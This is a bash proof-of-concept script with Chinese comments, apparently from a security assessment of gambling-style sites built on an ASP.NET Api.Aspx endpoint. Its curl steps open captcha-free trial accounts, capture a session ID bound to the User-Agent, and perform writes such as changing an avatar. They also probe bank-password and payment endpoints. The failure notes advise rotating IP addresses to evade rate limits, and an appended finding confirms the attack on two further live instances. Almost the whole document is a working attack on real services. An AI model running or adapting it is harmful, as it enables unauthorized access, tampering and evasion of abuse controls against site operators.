# 娱乐 Api.Aspx：Cid + User-Agent 双因子会话 → 匿名开号后直接执行写操作（UserSetAvatar）
# 前置：目标暴露 https://<HOST>//Api.Aspx 单入口 ASP.NET API；匿名；无需 Cookie/账号/验证码
# 关键点：会话 = query 参数 Cid + 完全一致的 User-Agent；Cookie:PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
set -u

HOST="${1:-https://<HOST>:<PORT>}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36}"
UA_OTHER="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.143 Safari/537.36"
REF="$HOST//"
API="$HOST//Api.Aspx"
SLP=3
CURL="curl -k -s"

jget { sed -n "s/.*\"$1\":\"\{0,1\}\([^\",}]*\).*/\1/p"; }

echo "=== [0] 指纹 ==="
$CURL -A "$UA" -H "Referer: $REF" -o /dev/null -w 'HTTP %{http_code} len %{size_download}\n' "$API?ac=GetWebConfig"
sleep $SLP

echo "=== [1] 无验证码开号，签发 Cid ==="
PASS="Test$(date +%s)"
RESP=$($CURL -A "$UA" -H "Referer: $REF" "$API?ac=UserRegisterTest&pass=$PASS")
echo "$RESP"
CID=$(echo "$RESP" | jget Cid)
UID_=$(echo "$RESP" | jget UserId)
[ -z "$CID" ] && { echo "[!] 未拿到 Cid：看是否 Status:5 人机验证 / Status:1 频率限制"; exit 1; }
echo "Cid=$CID UserId=$UID_"
sleep $SLP

echo "=== [2] 会话基线（Cid 走 query + 同 UA）==="
BASE=$($CURL -A "$UA" -H "Referer: $REF" "$API?ac=GetUserInfo&Cid=$CID")
echo "$BASE"
AV0=$(echo "$BASE" | jget Avatar); UID0=$(echo "$BASE" | jget UserId)
[ "$UID0" = "0" ] && { echo "[!] 回落游客：Cid 无效/过期，或 UA 与开号时不一致"; exit 1; }
sleep $SLP

echo "=== [3] 阴性对照：同一 Cid 换 UA ⇒ 应回落游客 UserId:0（证明会话绑 UA）==="
$CURL -A "$UA_OTHER" -H "Referer: $REF" "$API?ac=GetUserInfo&Cid=$CID"
echo; sleep $SLP

echo "=== [4] 写操作：改头像 ==="
NEWAV="avatar_35.png"
$CURL -A "$UA" -H "Referer: $REF" "$API?ac=UserSetAvatar&Avatar=$NEWAV&Cid=$CID"
echo; sleep $SLP

echo "=== [5] 回读确认落库 ==="
AFTER=$($CURL -A "$UA" -H "Referer: $REF" "$API?ac=GetUserInfo&Cid=$CID")
echo "$AFTER"
AV1=$(echo "$AFTER" | jget Avatar)
echo "Avatar: $AV0 -> $AV1"
[ "$AV1" = "$NEWAV" ] && echo "[+] 写操作真实落库" || echo "[-] 未落库，结论不成立"

echo "=== [6] 同会话其他写接口对照（确认走会话鉴权而非公开）==="
$CURL -A "$UA" -H "Referer: $REF" "$API?ac=UserSign&Cid=$CID"; echo; sleep $SLP
$CURL -A "$UA" -H "Referer: $REF" "$API?ac=EditBankPass&OldPass=1&NewPass=2&Cid=$CID"; echo; sleep $SLP
$CURL -A "$UA" -H "Referer: $REF" "$API?ac=ApplyPaymentSave&Cid=$CID"; echo

# ================= 判据 / 失败原因 =================
# 成立三件套：
# a. UserRegisterTest 返回 Status:0 + Cid（无验证码、无凭据）
# b. 同 UA + Cid(query) 的 GetUserInfo 返回真实 UserId/Balance；换 UA 立刻 UserId:0
# c. UserSetAvatar 返回 Status:0「成功设置头像!」，且回读 Avatar 已变
# 失败：
# - Status:5「请先完成人机验证!」→ 试玩分支已挂验证码
# - Status:1「您的操作过于频繁」→ 单 IP 节流，换出口 IP / 间隔 ≥3s
# - GetUserInfo 恒为 UserId:0 → Cid 过期(通常短 TTL) / 用了 Cookie 传 Cid / UA 与开号不一致
# - UserSetAvatar 返回「试玩账号不允许此操作」→ 该实例对试玩号设了写限制，试其他写接口或正式号
# 注意：Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX

# ==================== 同族实例追加验证（2026-11-08， finding_id=20）====================
# :8166「9B娱乐」（UserId=815005）与 :8175「2028娱乐」（UserId=904111）两站同样成立：
# 1) GET ?ac=UserRegisterTest&pass=<任意> → {"Status":0,"UserId":<n>,"Cid":"<REDACTED>","Message":"恭喜您，注册成功!"}
# 2) GET ?ac=UserSetAvatar&Cid=<CID>&Avatar=avatar_7.png（同一 UA）
# → {"Status":0,"Message":"成功设置头像!"}
# 3) GET ?ac=GetUserInfo&Cid=<CID> 回读 → "Avatar":"avatar_7.png" ⇒ 写操作确认落库
# 4) 对照（同一会话）：ac=SendChatRoom → {"Status":3,"Message":"试玩账号禁止发言!"}
# ac=SendServiceMessage → {"Status":2,"Message":"请先加入正式会员!"}
# 匿名对照：ac=UserLogin / ac=GetPhoneVerify → {"Status":5,"Message":"请先完成人机验证!"}
# 结论：免验证码开出的试玩会话既能读（GetUserInfo）也能写（UserSetAvatar 落库），
# 但发言/入会类动作有业务白名单限制——试玩号是「可写账户原语」，不是全功能身份。
